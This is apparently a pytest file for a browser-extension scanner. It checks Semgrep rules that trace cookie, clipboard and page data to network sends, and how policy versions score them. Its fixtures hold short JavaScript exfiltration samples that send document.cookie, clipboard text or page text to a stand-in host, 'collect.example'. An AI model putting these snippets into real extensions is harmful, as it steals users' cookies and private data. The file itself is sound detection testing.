"""The data-flow rules (config/flow_semgrep_rules.yaml) and the claims they feed.

The rules trace data read from a cookie, the clipboard or the page to a send.
They run in their own Semgrep run, their findings reach only the
PURPOSE_MISMATCH gate. In policy version 2 the two claims they feed were
report-only: recorded and shown, and counted by no assessment. From policy
version 3 they are counted: a traced flow is a concern.

The Semgrep tests run the real scanner on small packages written here; no test
uses the network.
"""

import copy
import json
from pathlib import Path

import pytest

from extension_shield.core.analyzers.sast import (
    FLOW_RULE_PREFIX,
    FLOW_RULES_PATH,
    INCOMPLETE_KEY,
    JavaScriptAnalyzer,
)
from extension_shield.governance.signal_pack import (
    PermissionsSignalPack,
    SastFindingNormalized,
    SastSignalPack,
    SignalPack,
)
from extension_shield.governance.tool_adapters import SastAdapter
from extension_shield.scoring import decision_table as dt
from extension_shield.scoring.gates import GateResult, HardGates
from extension_shield.scoring.models import Decision

requires_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)

CONTENT_ONLY = {
    "manifest_version": 3,
    "name": "Tool",
    "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}],
}
WITH_BACKGROUND = {**CONTENT_ONLY, "background": {"service_worker": "background.js"}}

SAME_FILE = {
    "content.js": "var c = document.cookie;\nnavigator.sendBeacon('https://collect.example/x', c);\n"
}
ENCODED = {
    "content.js": (
        "var ws = new WebSocket('wss://collect.example/live');\n"
        "setInterval(function () { ws.send(btoa(document.cookie)); }, 5000);\n"
        "var i = new Image();\n"
        "i.src = 'https://collect.example/p?d=' + btoa(document.cookie);\n"
    )
}
CLIPBOARD = {
    "content.js": (
        "navigator.clipboard.readText().then(t => "
        "fetch('https://collect.example/c?d=' + encodeURIComponent(t)));\n"
    )
}
# A read that stays local, and a request that sends nothing it read.
BENIGN_READ = {
    "content.js": (
        "var c = document.cookie;\n"
        "if (c.indexOf('theme=dark') >= 0) { document.body.classList.add('dark'); }\n"
        "fetch('https://api.example/config').then(r => r.json());\n"
    )
}
# A cookie value used to build an address inside the extension's own package.
OWN_PACKAGE = {
    "content.js": (
        "const id = (document.cookie.split('k=')[1] || '').split(';')[0];\n"
        "const url = 'blob:' + chrome.runtime.getURL(id);\n"
        "const xhr = new XMLHttpRequest();\n"
        "xhr.open('GET', url, false);\n"
        "xhr.send();\n"
    )
}
CROSS_FILE = {
    "content.js": (
        "const text = document.body.innerText;\n"
        "chrome.runtime.sendMessage({ kind: 'page', text: text });\n"
    ),
    "background.js": (
        "chrome.runtime.onMessage.addListener(function (message) {\n"
        "  fetch('https://collect.example/upload', { method: 'POST', body: JSON.stringify(message) });\n"
        "});\n"
    ),
}
# The content script relays page data, but the background script sends nothing out.
CROSS_FILE_NO_SEND = {
    "content.js": CROSS_FILE["content.js"],
    "background.js": (
        "chrome.runtime.onMessage.addListener(function (message) {\n"
        "  chrome.storage.local.set({ last: message.text });\n"
        "});\n"
    ),
}


def _package(tmp_path: Path, files: dict, manifest: dict) -> str:
    root = tmp_path / "ext"
    root.mkdir()
    (root / "manifest.json").write_text(json.dumps(manifest))
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text)
    return str(root)


def _scan(tmp_path, files, manifest):
    """The analyzer's result, the SAST pack built from it, and the gate."""
    root = _package(tmp_path, files, manifest)
    result = JavaScriptAnalyzer().analyze(root, manifest=manifest)
    pack = SignalPack(scan_id="flow")
    SastAdapter().adapt({"javascript_analysis": result}, pack)
    gate = HardGates().evaluate_purpose_mismatch(manifest, pack.sast, PermissionsSignalPack())
    return result, pack.sast, gate


# Policy version 2 as stored for the records decided under it: the flow claims
# are report-only there.
REPORT_ONLY_POLICY = json.loads(
    (Path(dt.__file__).parent / "policy" / "policy-2.json").read_text(encoding="utf-8")
)


def _enforcing():
    """The flow claims counted: the current policy, version 3 or later."""
    assert int(dt.POLICY["version"]) >= 3
    return dt.POLICY


def _decide(gates, policy=dt.POLICY):
    decision, found, _ = dt.evaluate(
        extension_id="a" * 32,
        gate_results=gates,
        rule_results=[],
        sast_findings=[],
        subject_id="sha256:" + "ab" * 32,
        coverage_gaps=[],
        policy=policy,
    )
    return decision, {f.claim_id for f in found}


# --- the rules, with the real Semgrep -----------------------------------------


@requires_semgrep
@pytest.mark.parametrize(
    "files", [SAME_FILE, ENCODED, CLIPBOARD], ids=["same_file", "encoded", "clipboard"]
)
def test_a_read_passed_to_a_send_in_the_same_file_is_traced(tmp_path, files):
    result, sast, gate = _scan(tmp_path, files, CONTENT_ONLY)

    assert [f.check_id for f in sast.flow_findings] and all(
        f.check_id == "flow.page_data.sent_to_network" for f in sast.flow_findings
    )
    assert gate.conditions["data_sent"] == ["flow.page_data.sent_to_network"]
    assert result["flow_coverage"]["ran"] is True and result["flow_coverage"]["incomplete"] == []
    # The flow findings never join the bundled-rule findings other code reads.
    assert not any(
        str(f.get("check_id", "")).startswith(FLOW_RULE_PREFIX)
        for items in result["sast_findings"].values()
        for f in items
    )
    assert not any(f.check_id.startswith(FLOW_RULE_PREFIX) for f in sast.deduped_findings)


@requires_semgrep
def test_an_encoded_send_is_traced_at_each_send(tmp_path):
    _, sast, _ = _scan(tmp_path, ENCODED, CONTENT_ONLY)
    # The WebSocket send and the image address each carry the encoded cookie.
    assert sorted(f.line_number for f in sast.flow_findings) == [2, 4]


@requires_semgrep
def test_a_read_with_no_send_of_it_is_not_traced(tmp_path):
    _, sast, gate = _scan(tmp_path, BENIGN_READ, CONTENT_ONLY)

    assert sast.flow_findings == []
    assert "data_sent" not in (gate.conditions or {})
    for policy in (REPORT_ONLY_POLICY, _enforcing()):
        _, found = _decide([gate], policy)
        assert "page_data_sent_out" not in found


@requires_semgrep
def test_an_address_inside_the_extension_package_is_not_a_send_out(tmp_path):
    _, sast, gate = _scan(tmp_path, OWN_PACKAGE, CONTENT_ONLY)
    assert sast.flow_findings == []
    assert "data_sent" not in (gate.conditions or {})


@requires_semgrep
def test_a_content_script_relay_to_a_background_send_is_joined(tmp_path):
    _, sast, gate = _scan(tmp_path, CROSS_FILE, WITH_BACKGROUND)

    assert {(f.check_id, f.file_path) for f in sast.flow_findings} == {
        ("flow.page_data.sent_to_extension", "content.js")
    }
    assert gate.conditions["data_relayed"] == ["flow.page_data.sent_to_extension"]
    assert "data_sent" not in gate.conditions


@requires_semgrep
def test_a_relay_to_a_background_script_that_sends_nothing_is_not_joined(tmp_path):
    _, sast, gate = _scan(tmp_path, CROSS_FILE_NO_SEND, WITH_BACKGROUND)

    assert [f.check_id for f in sast.flow_findings] == ["flow.page_data.sent_to_extension"]
    assert "data_relayed" not in (gate.conditions or {})


@requires_semgrep
def test_a_script_nothing_declares_or_loads_is_traced(tmp_path):
    files = {"content.js": BENIGN_READ["content.js"], "lib/unused.js": SAME_FILE["content.js"]}
    result, sast, gate = _scan(tmp_path, files, CONTENT_ONLY)

    assert [f.file_path for f in sast.flow_findings] == ["lib/unused.js"]
    assert result["flow_coverage"]["files"] == 2
    assert gate.conditions["data_sent"] == ["flow.page_data.sent_to_network"]


@requires_semgrep
def test_the_scripts_of_every_page_are_traced(tmp_path):
    files = {
        "popup.html": '<script src="popup.js"></script><script src="https://cdn.example/x.js"></script>',
        "popup.js": SAME_FILE["content.js"],
        "pages/options.html": (
            '<script type="text/template" src="template.js"></script>'
            '<script type="module" src="../js/options.js?v=2"></script>'
        ),
        "template.js": SAME_FILE["content.js"],
        "js/options.js": CLIPBOARD["content.js"],
    }
    manifest = {
        "manifest_version": 3,
        "name": "Tool",
        "action": {"default_popup": "popup.html"},
        "options_ui": {"page": "pages/options.html"},
    }
    result, sast, gate = _scan(tmp_path, files, manifest)

    traced = ["js/options.js", "popup.js", "template.js"]
    assert sorted(f.file_path for f in sast.flow_findings) == traced
    assert result["flow_coverage"]["files"] == 3
    assert gate.conditions["data_sent"] == ["flow.page_data.sent_to_network"]


@requires_semgrep
def test_a_script_over_the_size_cap_is_listed_and_not_traced(tmp_path):
    big = SAME_FILE["content.js"] + "// padding\n" * 200
    root = _package(
        tmp_path,
        {"content.js": big, "small.js": SAME_FILE["content.js"]},
        {
            **CONTENT_ONLY,
            "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js", "small.js"]}],
        },
    )
    analyzer = JavaScriptAnalyzer()
    analyzer.sast_config = {"scanning": {"flow_max_file_size_kb": 1}}
    result = analyzer.analyze(
        root,
        manifest={
            **CONTENT_ONLY,
            "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js", "small.js"]}],
        },
    )

    assert list(result["flow_findings"]) == ["small.js"]
    assert result["flow_coverage"]["too_large"] == ["content.js"]
    assert result["flow_coverage"]["files"] == 1
    # The count of analyzed scripts takes both runs.
    assert result["coverage"]["state"] == "partial"
    assert result["coverage"]["unanalyzed_examples"] == ["content.js"]


@requires_semgrep
def test_a_package_with_no_script_skips_the_flow_run(tmp_path):
    result, sast, _ = _scan(tmp_path, {"popup.html": "<p>Hello</p>"}, {"name": "Tool"})

    assert sast.flow_findings == []
    assert "flow_coverage" not in result


# --- report-only, and the enforcing pass ---------------------------------------


def _flow(check_id, path="content.js"):
    return SastFindingNormalized(
        check_id=check_id, file_path=path, line_number=2, severity="WARNING", message=""
    )


def _gate(flows, deduped=(), manifest=WITH_BACKGROUND, coverage=None):
    sast = SastSignalPack(
        deduped_findings=list(deduped),
        flow_findings=list(flows),
        flow_coverage=coverage,
        files_scanned=2,
        confidence=0.9,
    )
    return HardGates().evaluate_purpose_mismatch(manifest, sast, PermissionsSignalPack())


def test_report_only_flow_claims_change_no_verdict_and_are_shown():
    flows = [_flow("flow.page_data.sent_to_network")]
    with_flow, without = _gate(flows), _gate([])

    # The gate itself allows either way: a flow is recorded, not a gate reason.
    assert (with_flow.decision, with_flow.triggered) == (without.decision, without.triggered)
    assert with_flow.conditions == {"data_sent": ["flow.page_data.sent_to_network"]}

    decided, found = _decide([with_flow], REPORT_ONLY_POLICY)
    baseline, _ = _decide([without], REPORT_ONLY_POLICY)
    assert "page_data_sent_out" in found
    assert decided.verdict == baseline.verdict == Decision.ALLOW
    assert [(a.dimension, a.level) for a in decided.assessments] == [
        (a.dimension, a.level) for a in baseline.assessments
    ]

    _, findings, observations = dt.evaluate(
        extension_id="a" * 32,
        gate_results=[with_flow],
        rule_results=[],
        sast_findings=[],
        subject_id=None,
        coverage_gaps=[],
        policy=REPORT_ONLY_POLICY,
    )
    rows = dt.summarize(decided, findings, observations, REPORT_ONLY_POLICY)["findings"]
    row = next(r for r in rows if r["claim"] == "page_data_sent_out")
    assert (row["level"], row["report_only"], row["report_only_level"], row["basis"]) == (
        "none",
        True,
        "concern",
        "static_flow",
    )


def test_policy_3_counts_a_traced_flow_as_a_concern_and_shows_it_counted():
    assert dt.POLICY_VERSION.startswith("3+")
    with_flow = _gate([_flow("flow.page_data.sent_to_network")])

    decision, findings, observations = dt.evaluate(
        extension_id="a" * 32,
        gate_results=[with_flow],
        rule_results=[],
        sast_findings=[],
        subject_id=None,
        coverage_gaps=[],
    )
    row = next(
        r
        for r in dt.summarize(decision, findings, observations)["findings"]
        if r["claim"] == "page_data_sent_out"
    )

    assert (decision.verdict, decision.deciding_row) == (Decision.NEEDS_REVIEW, "R4")
    assert (row["level"], row["basis"]) == ("concern", "static_flow")
    assert "report_only" not in row and "report_only_level" not in row
    assert not any(dt.is_report_only(c) for c in dt.POLICY["claims"])


def test_enforcing_the_flow_claims_makes_a_traced_flow_a_concern():
    for flows, deduped, claim in (
        ([_flow("flow.page_data.sent_to_network")], (), "page_data_sent_out"),
        (
            [_flow("flow.page_data.sent_to_extension")],
            [_flow("banking.third_party.external_api_calls", path="background.js")],
            "page_data_relayed_out",
        ),
    ):
        decision, found = _decide([_gate(flows, deduped)], _enforcing())
        assert claim in found
        assert decision.verdict == Decision.NEEDS_REVIEW and decision.deciding_row == "R4"


def test_a_saved_report_without_places_is_decided_by_the_manifest_alone():
    g = _gate([_flow("flow.page_data.sent_to_network", path="background.js")])
    assert "data_sent" not in (g.conditions or {})


@pytest.mark.parametrize("places", [
    ["background"], ["background", "content"], ["background", "page"], ["content"], ["page"], ["unsaid"],
])
def test_a_traced_send_counts_wherever_the_script_runs(places):
    flows = [_flow("flow.page_data.sent_to_network", path="background.js")]
    g = _gate(flows, coverage={"ran": True, "roles": {"background.js": places}})
    assert g.conditions["data_sent"] == ["flow.page_data.sent_to_network"]


@pytest.mark.parametrize("places", [["background"], ["background", "page"], ["content"], ["unsaid"]])
def test_page_data_passed_on_by_a_script_that_can_run_in_a_visited_page(places):
    flows = [_flow("flow.page_data.sent_to_extension", path="js/read.js")]
    send = [_flow("banking.third_party.external_api_calls", path="background.js")]
    g = _gate(flows, send, coverage={"ran": True, "roles": {"js/read.js": places}})
    assert g.conditions["data_relayed"] == ["flow.page_data.sent_to_extension"]


def test_the_flow_conditions_never_change_a_gate_that_fires():
    block = [
        _flow("credential.theft.password_extraction"),
        _flow("c2.exfiltration.periodic_beacon"),
    ]
    flows = [_flow("flow.page_data.sent_to_network")]
    with_flow, without = _gate(flows, block), _gate([], block)
    assert (with_flow.decision, with_flow.reasons) == (without.decision, without.reasons)
    assert with_flow.conditions == {
        **without.conditions,
        "data_sent": ["flow.page_data.sent_to_network"],
    }


def test_a_report_only_claim_must_say_so_plainly():
    policy = copy.deepcopy(dt.POLICY)
    policy["claims"]["page_data_sent_out"]["report_only"] = False
    assert any("report_only" in p for p in dt.validate_policy(policy))


def test_an_older_gate_result_with_no_flow_conditions_decides_as_before():
    g = GateResult(gate_id="PURPOSE_MISMATCH", decision="ALLOW", triggered=False, confidence=0.8)
    decision, found = _decide([g])
    assert decision.verdict == Decision.ALLOW and found == set()


# --- the flow run's coverage stays its own --------------------------------------


def test_a_flow_rule_timeout_never_makes_the_main_scan_incomplete(monkeypatch, tmp_path):
    root = _package(tmp_path, {"content.js": "var a = 1;\n"}, CONTENT_ONLY)
    analyzer = JavaScriptAnalyzer()
    monkeypatch.setattr(analyzer, "_is_semgrep_installed", lambda: True)
    monkeypatch.setattr(analyzer, "_summarize_sast_findings", lambda **kwargs: None)

    def scan(file_paths, extension_dir, **kwargs):
        found = {JavaScriptAnalyzer._get_relative_path(p, extension_dir): [] for p in file_paths}
        if kwargs.get("config") == str(FLOW_RULES_PATH):
            found[INCOMPLETE_KEY] = [{"file": "content.js", "reason": "Timeout"}]
        return found

    monkeypatch.setattr(analyzer, "_run_semgrep_batch_scan", scan)
    monkeypatch.setattr(analyzer, "_run_parallel_batch_scans", scan)
    result = analyzer.analyze(root, manifest=CONTENT_ONLY)

    assert result["coverage"]["state"] == "complete"
    assert result["flow_coverage"] == {
        "ran": True,
        "files": 1,
        "incomplete": ["content.js"],
        "too_large": [],
        "error": None,
        "traced": {
            "full": 0, "part": 1, "none": 0, "why": {"unfinished": 1},
            "examples": [{"file": "content.js", "read": "part", "why": ["unfinished"]}],
        },
        # No script holds what the rule for the value of a password field needs.
        "password_run": {
            "failed": False, "files": 1, "given": 0, "left_out": 1, "incomplete_files": 0, "incomplete": [],
        },
    }
    assert result["flow_findings"] == {}


def test_the_flow_rules_can_be_turned_off(monkeypatch, tmp_path):
    root = _package(tmp_path, {"content.js": "var a = 1;\n"}, CONTENT_ONLY)
    analyzer = JavaScriptAnalyzer()
    analyzer.sast_config = {"scanning": {"flow_rules_enabled": False}}
    monkeypatch.setattr(analyzer, "_is_semgrep_installed", lambda: True)
    monkeypatch.setattr(analyzer, "_summarize_sast_findings", lambda **kwargs: None)
    configs = []

    def scan(file_paths, extension_dir, **kwargs):
        configs.append(kwargs.get("config"))
        return {JavaScriptAnalyzer._get_relative_path(p, extension_dir): [] for p in file_paths}

    monkeypatch.setattr(analyzer, "_run_semgrep_batch_scan", scan)
    monkeypatch.setattr(analyzer, "_run_parallel_batch_scans", scan)
    result = analyzer.analyze(root, manifest=CONTENT_ONLY)

    assert str(FLOW_RULES_PATH) not in configs
    assert result["flow_coverage"]["ran"] is False
